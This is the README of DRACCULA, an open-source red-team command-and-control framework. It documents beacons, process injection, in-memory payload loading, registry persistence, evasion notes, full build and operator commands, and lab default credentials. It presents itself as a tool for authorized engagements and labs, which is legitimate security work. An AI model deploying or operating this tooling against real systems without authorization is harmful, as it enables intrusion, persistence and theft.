# DRACCULA

**Multiplayer command & control written in [Blood](https://blood-lang.org/) 0.0.30 — KCP over UDP, ChaCha20-Poly1305, hybrid X25519 + ML-KEM-768 handshake, Linux + Windows beacons, raw Blood PIC payloads, operator CLI, web UI, and a native GPU operator console.**

![DRACCULA 0.0.6](https://img.shields.io/badge/DRACCULA-0.0.6-ff4d4d)
![PQC](https://img.shields.io/badge/handshake-X25519%20%2B%20ML--KEM--768-ff4d4d)
![Blood PIC](https://img.shields.io/badge/payloads-Blood%20PIC-ff4d4d)
![Blood 0.0.30](https://img.shields.io/badge/Blood-0.0.30-ff4d4d)
![Linux + Windows](https://img.shields.io/badge/beacons-Linux%20%2B%20Windows-ff4d4d)
![Transport](https://img.shields.io/badge/transport-KCP%2FUDP-ff4d4d)
![License: Unlicense](https://img.shields.io/badge/license-Unlicense-ff4d4d)
[![X @syndrowm](https://img.shields.io/badge/X-@syndrowm-000000?logo=x&logoColor=white)](https://x.com/syndrowm)

[GitHub Pages](https://syndrowm.github.io/draccula/) · [X / Twitter @syndrowm](https://x.com/syndrowm)

> **For authorized red-team engagements, CTFs, and isolated lab use only.** The default PSK and demo accounts are lab defaults; rebuild and rotate them before real use.

> **0.0.6 — Hybrid PQC:** beacon sessions use a hybrid X25519 + ML-KEM-768 (FIPS 203) key agreement. HELLO carries the beacon's X25519 public key and ML-KEM-768 encapsulation key, HELLO_ACK returns the server's X25519 public key and ML-KEM-768 ciphertext, and the per-session key mixes both shared secrets plus the handshake transcript. Builds on 0.0.5's Argon2id operator passwords, bearer tokens with TTL, login lockout, loopback-default listeners, persistent teamserver state, rotating `audit.log`, and 64-packet replay window. See [`docs/roadmap.md`](docs/roadmap.md) for remaining work.

## Demo

[![Watch the 0.0.6 release film](media/release-0.0.6.png)](media/release-0.0.6.mp4)

[![Watch the www.draccula.com demo](media/draccula-com-demo.png)](media/draccula-com-demo.mp4)

[![Watch Blood in the Wire](media/draccula-blood-in-the-wire.png)](media/draccula-blood-in-the-wire.mp4)

[![Watch the 0.0.4 release film](media/release-0.0.4.png)](media/release-0.0.4.mp4)

[![Watch the 0.0.3 release film](media/release-0.0.3.png)](media/release-0.0.3.mp4)

[![Watch the 0.0.2 release film](media/poster.png)](media/release-0.0.2.mp4)

[![Watch the DRACCULA demo](media/demo-poster.png)](media/demo.mp4)

- **0.0.6 release film** — 30.0 s, 1920×1080, 60 fps, H.264 + AAC stereo. A gothic 96 BPM release film for **Hybrid PQC**: harvest-now/decrypt-later, the two-secret hybrid key agreement, the X25519 + ML-KEM-768 handshake (HELLO ek 1,184 B → HELLO_ACK ct 1,088 B → transcript-bound `c2/session/v3`), the FIPS 203 module lattice, byte sizes and OpenSSL 3.5 KAT interop, a live handshake log, `exec … echo hybrid-ok` operator proof, and Clot hopping across the ledge into the finale. Score: choir, glass FM arpeggio, Reese sub, braams, boom, risers and handshake foley. Source: [`marketing/bloodshot/draccula_006_film/draccula_006.bloodsrc`](marketing/bloodshot/draccula_006_film/draccula_006.bloodsrc).
- **www.draccula.com** — 40.0 s, 1920×1080, 60 fps. Code-first Bloodshot demo film for [www.draccula.com](https://www.draccula.com): opens with the **FOR EDUCATIONAL PURPOSES ONLY** disclaimer card, then the red-**CC** DRACCULA title; the web UI (beacon sidebar, `sysinfo` output, injection modal), the operator CLI (`list`, `sysinfo`, `inject`), and the process-injection packet path and TARGET PID result, with jump zooms on each focus, Clot sneaking and dancing through every scene, and a dark gothic 90 BPM score (choir pads, harpsichord arpeggio, Reese drone, heartbeat kick, bells and risers) with foley. Source: [`marketing/bloodshot/draccula_com_film/draccula_com.bloodsrc`](marketing/bloodshot/draccula_com_film/draccula_com.bloodsrc).
- **Blood in the Wire** — 34.3 s, 1920×1080, 60 fps. Code-first film rendered with [Bloodshot](https://github.com/anomalyco/bloodshot): InkWater blood-wipe transitions, the DRACCULA wordmark with the **CC** in red (the C2 pun), Clot hopping and dancing through Blood → PIC, modular injection, chunked transport, multi-operator events, and the live CLI, with a synthesized 140 BPM score and foley. Source: [`marketing/bloodshot/draccula_film/draccula.bloodsrc`](marketing/bloodshot/draccula_film/draccula.bloodsrc).
- **0.0.4 release film** — 20.6 s, 1920×1080, 30 fps. 0.0.3 SLOP C2 gets stomped by the 0.0.4 DRACCULA logo, then Blood PIC emitter, modular process injection (`pic/modules/inject`), operator CLI injection, module manifest/source editors, 0.0.4 feature recap, and Clot mascot, with an original 140 BPM industrial groove-metal score from blood-sound. Source: [`marketing/legacy/make_release_video_004.py`](marketing/legacy/make_release_video_004.py) and [`marketing/bloodshot/draccula_metal.bloodsrc`](marketing/bloodshot/draccula_metal.bloodsrc).
- **0.0.3 release film** — 20.6 s, 1920×1080, 30 fps. Chunked transport overview (1.2 MB → 64 KiB CHUNK frames → KCP → reassembled), operator upload/download with SHA-256 match, 540,515-byte exec result, Clot mascot, and the 140 BPM London drill/grime score. Source: [`marketing/legacy/make_release_video_003.py`](marketing/legacy/make_release_video_003.py) and [`marketing/bloodshot/draccula_drill_grime.bloodsrc`](marketing/bloodshot/draccula_drill_grime.bloodsrc).
- **0.0.2 release film** — 20.6 s, 1920×1080, 30 fps. Original-style animated intro, memory-only payload overview, hello-world Blood editor (the pixel hacker jumps line to line), PIC build/emit, and a real operator CLI PIC run that lingers and zooms in on the output; heavy-bass 140 BPM dubstep with two drops (blood-sound score). Source: [`marketing/legacy/make_release_video.py`](marketing/legacy/make_release_video.py) and [`marketing/bloodshot/draccula_dubstep.bloodsrc`](marketing/bloodshot/draccula_dubstep.bloodsrc).

## Training

[![Operations 101 — interactive course](media/operations-101.png)](operations-101.html)

**Operations 101** is a 14-slide interactive course for beginning red team operators at [www.draccula.com/operations-101.html](https://www.draccula.com/operations-101.html) (source: [`operations-101.html`](operations-101.html)). It covers rules of engagement (interactive gate), the engagement lifecycle, kill chain and ATT&CK, recon, initial access scenarios, beaconing and C2 with an animated hybrid handshake and sleep/jitter lab, the operator terminal, an OPSEC exposure meter, a detection radar, a reporting builder, and a five-question knowledge check — with Clot the mascot popping up across the slides in thinking, pointing, stop, sneaking, scanning, reading, typing and cheering poses, plus keyboard/swipe navigation, an overview grid, and saved progress.

## PIC release (0.0.2)

DRACCULA 0.0.2 compiles Blood source to **raw position-independent code (PIC)** for Linux x86_64 and Windows x86_64. The output is a flat raw blob with its entry point at offset 0, using the C ABI:

```c
int32_t pic_entry(uint8_t *out_ptr, size_t out_len);
```

The payload writes output into `out_ptr` and returns the byte count. The beacon receives the blob as a task, allocates RW memory, copies the blob in, flips it to RX, and calls `pic_entry` indirectly; output is returned to the operator. Nothing is written to disk.

- **Targets:** Linux x86_64 and Windows x86_64.
- **Hello-world payload:** prints `hello from Blood PIC`.
- **Operator command:** `pic <beacon_id> <local_blob_path>`.
- **Package layout:** `pic/` holds the emitter (`pic/emit.blood`), linker script, freestanding runtime (`pic_rt.c`, `pic_inject.c`), simple examples in `examples/`, and included modules in `modules/` (`modules/inject`); `abi/` holds the shared flat-blob ABI contract.

```sh
# compile the hello-world Blood package to raw PIC blobs
./bin/pic-emit --package pic/examples/hello --target linux   --out payload-linux.bin
./bin/pic-emit --package pic/examples/hello --target windows --out payload-win.bin
```

```text
alpha ❯ pic <beacon_id> payload-linux.bin
  ┌─ result #12 · status 0 · 21 B
  hello from Blood PIC
```

## Features

- **Blood → PIC payloads** — compile Blood source to raw x86_64 PIC for Linux and Windows, loaded in-memory by the beacon and called through `pic_entry(out_ptr, out_len, in_ptr, in_len)`.
- **Blood PIC emitter** — `pic/emit.blood` compiles payloads and writes manifests entirely in Blood (no Python emitter dependency).
- **Modular process injection** — `inject <beacon_id> <pid> <blob>` is implemented as a PIC module (`pic/modules/inject` → `bin/inject-linux.bin` / `bin/inject-win.bin`). The teamserver loads the right module and sends it as a normal PIC task with PID + payload input; the beacon has no injection code or injection FFI imports. Linux uses `ptrace` + remote `mmap` + a trampoline; Windows resolves kernel32 from the PEB and uses `CreateRemoteThread`.
- **Multi-operator teamserver** — authenticated operators share live beacon state, task queue, and event feed; every task records the operator who ran it. Accounts are Argon2id hashes (`ops.txt`); web/API sessions use `Authorization: Bearer` tokens with a TTL (`--token-ttl`, default 12 h); repeated failed logins lock an account for 30 s.
- **Durable state + audit log** — beacons, tasks, results, and events persist under `--state DIR` (JSON snapshot + task blobs); in-flight tasks are re-queued after a restart, results are pruned at `--max-tasks`, and every login, task, result, and beacon transition is appended to `audit.log` (rotated at `--audit-max`).
- **Hybrid PQC key agreement** — every beacon session combines X25519 and ML-KEM-768 (FIPS 203, implemented in `src/mlkem.blood`). The session key is `SHA256("c2/session/v3" || X25519 shared || ML-KEM shared || beacon X25519 pub || server X25519 pub || ML-KEM ek || ML-KEM ciphertext || session_id LE)`, so the session stays secure if either algorithm is broken.
- **KCP/UDP beacon protocol** — reliable ordered UDP with retransmit, fast resend, windowing, and fragmentation. Each beacon enrolls with the PSK and then runs on its own hybrid X25519 + ML-KEM-768 session key; datagram nonces are per-direction counters with a 64-packet replay window.
- **Cross-platform beacons** — static stripped musl ELF for Linux and PE32+ for Windows. Same KCP/wire protocol; Windows branches for `cmd.exe`, `whoami`, `tasklist`, `ipconfig`/`netstat`, and HKCU Run persistence.
- **Native Blood UI** — GPU-rendered operator console built with `pkg/ui`: beacon sidebar, session actions, framed output, live events.
- **Web UI + API** — browser console served by the teamserver on `:8080` (bound to `127.0.0.1` by default; use `--bind 0.0.0.0` behind a tunnel or TLS reverse proxy for remote operators); includes PIC blob run and process-injection controls.
- **Styled operator CLI** — colored tables, event icons, framed results, pretty prompt, plus machine-readable one-shot `--exec` mode.
- **Chunked large-message transport** — tasks and results larger than 64 KiB are split into `CHUNK` frames and reassembled on the other side, lifting the KCP single-message limit; 1.2 MB upload/download round-trips are verified.

## Components

| Path | Description |
|---|---|
| `src/server.blood` | Teamserver: KCP/UDP listener (`:4000`), TCP operator server (`:4001`), web UI/API (`:8080`). |
| `src/beacon.blood` | Beacon: static Linux musl ELF and Windows x86_64 PE builds. |
| `src/kcp.blood` | KCP-compatible reliable UDP transport. |
| `src/wire.blood` | ChaCha20-Poly1305 datagram envelopes, hybrid X25519 + ML-KEM-768 per-beacon session keys, counter nonces with replay window. |
| `src/mlkem.blood` | ML-KEM-768 (FIPS 203) key encapsulation over std.crypto SHA3/SHAKE, cross-checked against OpenSSL 3.5. |
| `src/auth.blood` | Argon2id operator password hashing and `ops.txt` parsing. |
| `src/store.blood` | Persistent teamserver snapshot, task blobs, retention, and rotating audit log. |
| `src/msg.blood` | Binary typed message protocol. |
| `src/chunk.blood` | Application-level `CHUNK` framing and reassembly for large tasks/results. |
| `src/operator.blood` | Interactive and one-shot operator CLI. |
| `src/web.blood` | HTTP server for the web UI and JSON API. |
| `src/cli.blood`, `src/bytes.blood`, `src/codec.blood`, `src/vec.blood` | Shared CLI argument, little-endian reader, base64/UTF-8 codec, and fallible Vec helpers. |
| `pic/` | PIC emitter (`pic/emit.blood`): Blood source → raw flat x86_64 PIC blob, with linker script, freestanding runtime (`pic_rt.c`, `pic_inject.c`), `examples/` for simple payloads, `modules/` for included modules (`modules/inject`), and tests. |
| `abi/` | Shared PIC ABI contract: raw flat blob, entry at offset 0, `int32_t pic_entry(uint8_t *out_ptr, size_t out_len, const uint8_t *in_ptr, size_t in_len)`. |
| `web/index.html` | Browser UI served by the teamserver. |
| `index.html`, `operations-101.html` | Public GitHub Pages landing page and the **Operations 101** interactive training course (self-contained HTML/CSS/JS; uses relative `media/` paths). |
| `native-ui/` | Native Blood `pkg/ui` desktop operator console source. |
| `scripts/build-windows.sh` | Windows cross-compile helper. |
| `ops.txt` | Operator accounts as `name:argon2id$...` hashes (lab defaults: `admin`/`redteam`, `alpha`/`alphapass`, `bravo`/`bravopass`). Generate a hash with `./bin/server --hash-password <pass>`; plaintext entries are rejected. |
| `media/` | Demo videos and GIF (`draccula-005.gif` social spot, `draccula-com-demo.mp4` and `draccula-blood-in-the-wire.mp4` Bloodshot films), `release-0.0.2.mp4`, `release-0.0.3.mp4`, `release-0.0.4.mp4`, and `release-0.0.6.mp4` (+ `release-0.0.6.png` poster) release films, the `operations-101.png` course card, poster/title cards, release cards, and bundled OFL fonts. |
| `marketing/` | `bloodshot/` code-first film sources (`draccula_006_film/`, `draccula_com_film/`, `draccula_film/`, `draccula_005_film/`), shared sprite/font/audio assets (`bloodshot/assets/`), legacy Python media generators (`legacy/`), and launch-post draft. |
| `docs/` | Project glossary and roadmap (0.0.6 Hybrid PQC). |
| `media/clot/` | Clot mascot reference sheet, pose sheet, portrait, looping GIF, and web pose sprites (`clot-{stand,sit,jump,cheer,land,think,point,stop,sneak,scan,read,wave}.png`, exported by `marketing/legacy/make_clot_poses.py`). |

Build outputs go to `bin/` (`server`, `beacon`, `beacon.exe`, `operator`, `pic-emit`, `inject-linux.bin`, `inject-win.bin`, `c2ui`) and are not committed; build them with the commands below.

## Architecture

```text
                    UDP/4000 (KCP + ChaCha20-Poly1305)
  ┌──────────────────────────┐  ◀────────────────────────────  ┌──────────────────┐
  │  Teamserver              │                                  │  Beacon          │
  │  src/server.blood        │  ─────────────────────────────▶  │  Linux / Windows │
  │  tasks · events · auth   │        TASK / RESULT             │  static binary   │
  └──────┬─────────┬─────────┘                                  └──────────────────┘
         │         │
  TCP/4001│         │HTTP/8080
         ▼         ▼
  ┌────────────┐  ┌──────────────┐
  │ Operator   │  │ Web UI       │
  │ CLI        │  │ web/index.html│
  └────────────┘  └──────────────┘
         ▲
         │ HTTP/8080
  ┌────────────┐
  │ Native UI  │
  │ native-ui/ │
  └────────────┘
```

## Protocol

- **Transport:** KCP-compatible reliable ordered UDP (`src/kcp.blood`): 24-byte header (`conv, cmd, frg, wnd, ts, sn, una, len`), PUSH/ACK/WASK/WINS, sequence reassembly, RTO retransmit, fast resend, windowing.
- **Encryption:** each UDP datagram is `[u64 session_id LE][12-byte nonce][ChaCha20-Poly1305 ciphertext+tag]`, AAD = session id (`src/wire.blood`). HELLO/HELLO_ACK use the PSK-derived enrollment key (`SHA256("c2/psk/v3" || psk || session_id)`); HELLO carries the beacon's X25519 public key and ML-KEM-768 encapsulation key (1184 B), and HELLO_ACK carries the server's X25519 public key and ML-KEM-768 ciphertext (1088 B). Both sides derive the per-beacon session key with `SHA256("c2/session/v3" || X25519 shared || ML-KEM shared || beacon X25519 pub || server X25519 pub || ML-KEM ek || ML-KEM ciphertext || session_id LE)`. Nonces are `[4 zero bytes][u64 counter LE]`, one counter per direction; the receiver rejects duplicates and anything older than 64 packets.
- **Messages:** binary typed protocol (`src/msg.blood`): HELLO/HELLO_ACK, POLL, TASK, RESULT, CONFIG, PING/PONG, CHUNK.
- **Large messages:** `src/chunk.blood` splits payloads above 64 KiB into ordered `CHUNK` frames keyed by transfer ID and reassembles them before decoding the original TASK/RESULT.
- **Ops:** `exec`, `ls`, `download`, `upload`, `sysinfo`, `ps`, `netstat`, `sleep`, `exit`, `persist`, `cat`, `env`, `pic`, `inject`.
- **PIC loader:** `pic` tasks carry a raw flat blob in `arg1` and optional input bytes in `arg2`; the beacon allocates RW memory, copies the blob, protects it RX, calls `pic_entry(out_ptr, out_len, in_ptr, in_len)` indirectly, and returns the payload output.
- **Process injection:** `inject` tasks carry a target PID and a raw flat blob. The teamserver translates them into a `pic` task: it loads `bin/inject-linux.bin` or `bin/inject-win.bin` for the beacon OS, packs `u32 pid + u32 payload_len + payload` as input, and sends the module. The PIC module performs Linux `ptrace` + remote `mmap` + trampoline or Windows PEB-resolved kernel32 + `CreateRemoteThread`; the beacon itself has no injection FFI.
- **Multi-player:** multiple authenticated operators share beacon/task state; events (checkin/offline/task/result) are broadcast live to all connected operators; tasks record the operator name.
- **Beacon behavior:** stable per-install beacon ID from a random 16-byte seed persisted in `$TMPDIR/.draccula-beacon-id` (or `--id <seed>`), fresh random session ID, X25519 keypair, and ML-KEM-768 keypair per start, jittered poll (`--sleep` default 5000 ms, `--jitter` default 20%), resends HELLO until acked and every 30 s, static binary, defaults baked in so no secrets appear in `ps` when launched with no args.
- **Stealth notes:** encrypted UDP, no plaintext protocol strings on the wire, randomized session IDs and nonces, jittered polling, stripped static binary. The default PSK is compiled into the binary for lab convenience; rebuild with `--psk` for real engagements.

## Build

Requires `clang` 16+ and `musl-dev`/`musl-tools` for the static beacon. All commands run from the repository root.

```sh
export PATH=$HOME/.blood/bin:$PATH
blood test
blood build c2.server.main   -o bin/server   --release
blood build c2.operator.main -o bin/operator --release
blood build c2.beacon.main   -o bin/beacon   --release --target x86_64-unknown-linux-musl
blood build c2.pic_emit.main -o bin/pic-emit --release
./bin/pic-emit --package pic/modules/inject --target linux   --out bin/inject-linux.bin --manifest bin/inject-linux.json
./bin/pic-emit --package pic/modules/inject --target windows --out bin/inject-win.bin   --manifest bin/inject-win.json
# Windows cross-build (needs xwin MSVC/SDK libs + ~/.local/bin/win-clang wrapper)
scripts/build-windows.sh
```

## Run

```sh
# hash an operator password and add "name:<hash>" to ops.txt
./bin/server --hash-password 'new-password'

# teamserver: UDP 4000 for beacons, TCP 4001 + web 8080 bound to 127.0.0.1 by default.
# Flags: --bind (operator/web address), --udp-bind, --state (default state/), --token-ttl seconds,
#        --max-tasks, --audit-max bytes, --users (default ops.txt).
./bin/server --udp 4000 --tcp 4001 --web 8080 --psk 'blood-c2-lab-psk-2026' --users ops.txt

# beacon (defaults: --server 10.77.0.3:4000 --psk blood-c2-lab-psk-2026 --sleep 5000 --jitter 20;
# identity seed persisted in $TMPDIR/.draccula-beacon-id, override with --id <seed>)
./bin/beacon --server 127.0.0.1:4000

# web UI: open http://127.0.0.1:8080/ and log in with an ops.txt account

# operator (interactive)
./bin/operator --server 127.0.0.1:4001 --user alpha --pass alphapass
# one-shot (machine-readable)
./bin/operator --server 127.0.0.1:4001 --user alpha --pass alphapass --exec "list"
# one-shot with colors/framing
./bin/operator --server 127.0.0.1:4001 --user alpha --pass alphapass --pretty --exec "sysinfo <beacon_id>"

# compile the hello-world Blood package to raw PIC (see abi/ for the contract),
# then run the blob in-memory on a beacon
./bin/pic-emit --package pic/examples/hello --target linux --out payload-linux.bin
./bin/operator --server 127.0.0.1:4001 --user alpha --pass alphapass --pretty --exec "pic <beacon_id> payload-linux.bin"

# inject the same blob into a remote process on the beacon host
./bin/operator --server 127.0.0.1:4001 --user alpha --pass alphapass --pretty --exec "inject <beacon_id> <pid> payload-linux.bin"
```

Operator commands: `list`, `events`, `tasks <beacon_id>`, `exec <id> <cmd...>`, `ls <id> [path]`, `clear`,
`cat <id> <path>`, `download <id> <remote> [local]`, `upload <id> <local> <remote>`, `pic <id> <local_blob_path>`, `inject <id> <pid> <local_blob_path>`,
`sysinfo|ps|netstat|env <id>`, `sleep <id> <ms> <jitter%>`, `persist <id>`, `exit-beacon <id>`,
`result <task_id>`, `wait <task_id>`, `raw <line>`, `quit`.

## Native UI build (Linux)

`pkg/ui` needs Clang 19+, `lld-19`, wgpu-native v29, Vulkan, and the Wayland/XCB/xkbcommon/FreeType/HarfBuzz/Fontconfig dev packages. On this host these are installed (`clang-19`, `lld-19`, `mesa-vulkan-drivers`, wgpu-native v29 in `/usr/local/{include,lib}`, wrapper `~/.local/bin/wgpu-clang`).

```sh
cd native-ui
BLOOD_CC=$HOME/.local/bin/wgpu-clang blood build c2ui.main -o ../bin/c2ui --release
DISPLAY=:0 ./../bin/c2ui --server 127.0.0.1:8080 --user alpha --pass alphapass
```

Verified headless under Xvfb (1280×800): login, beacon list, beacon selection, `sysinfo` and `exec` tasks rendered in the output console.

## Windows build

Cross-compiled from Linux with `x86_64-pc-windows-msvc`:

- Toolchain: `clang-19`, `lld-19` (Debian bookworm packages).
- MSVC CRT + Windows SDK import libs: fetched with `xwin` (`~/.local/xwin`, 631 MB): `kernel32.lib`, `synchronization.lib`, `bcrypt.lib`, `ws2_32.lib`, `legacy_stdio_definitions.lib`, `msvcrt.lib`, `ucrt.lib`, `vcruntime.lib`.
- Wrapper `~/.local/bin/win-clang`:

  ```sh
  #!/bin/sh
  XWIN="$HOME/.local/xwin"
  exec /usr/bin/clang-19 --target=x86_64-pc-windows-msvc -fuse-ld=lld \
    -Wl,/libpath:"$XWIN/crt/lib/x86_64" \
    -Wl,/libpath:"$XWIN/sdk/lib/um/x86_64" \
    -Wl,/libpath:"$XWIN/sdk/lib/ucrt/x86_64" "$@"
  ```

- Build: `scripts/build-windows.sh` → `bin/beacon.exe` (578 KB PE32+).
- Tested under Wine 8.0: check-in, `sysinfo`, `exec ver`, `ls`, `cat`, `env`, `sleep`, `upload`, `download`, `persist` (HKCU Run), and `inject` into a Windows test process through the `inject-win.bin` PIC module. `ps`/`netstat` call `tasklist` / `ipconfig`+`netstat`, which real Windows has.

## Limitations

- Windows cross-compilation (`x86_64-pc-windows-msvc`) requires xwin MSVC/SDK libs.
- KCP `frg` is 8-bit, so a single KCP message is capped at ~350 KB; application-level `CHUNK` frames lift this. Beacon `download` and `exec` output are capped at 4 MB per task.
- PIC payloads are raw x86_64 blobs for Linux and Windows only; the beacon loader provides a 64 KiB output buffer.
- `std.crypto` is marked unaudited/pre-alpha by Blood; acceptable for lab use, evaluate before production.
- ML-KEM-768 is implemented in-tree in `src/mlkem.blood` (cross-checked against OpenSSL 3.5 ML-KEM-768) and is not formally audited or constant-time-hardened; evaluate before production.

## Documentation

- [`docs/glossary.md`](docs/glossary.md) — project, protocol, payload, and mascot terminology.
- [`docs/roadmap.md`](docs/roadmap.md) — 0.0.6 Hybrid PQC checklist, release history, and follow-ups.
- [`operations-101.html`](operations-101.html) — Operations 101 interactive training course for beginning red team operators.

## License

Released into the public domain under the [Unlicense](LICENSE). See [`LICENSE`](LICENSE).

DRACCULA is provided for authorized security testing, red-team engagements, and isolated lab environments only. Do not use it against systems you do not own or have explicit written permission to test.
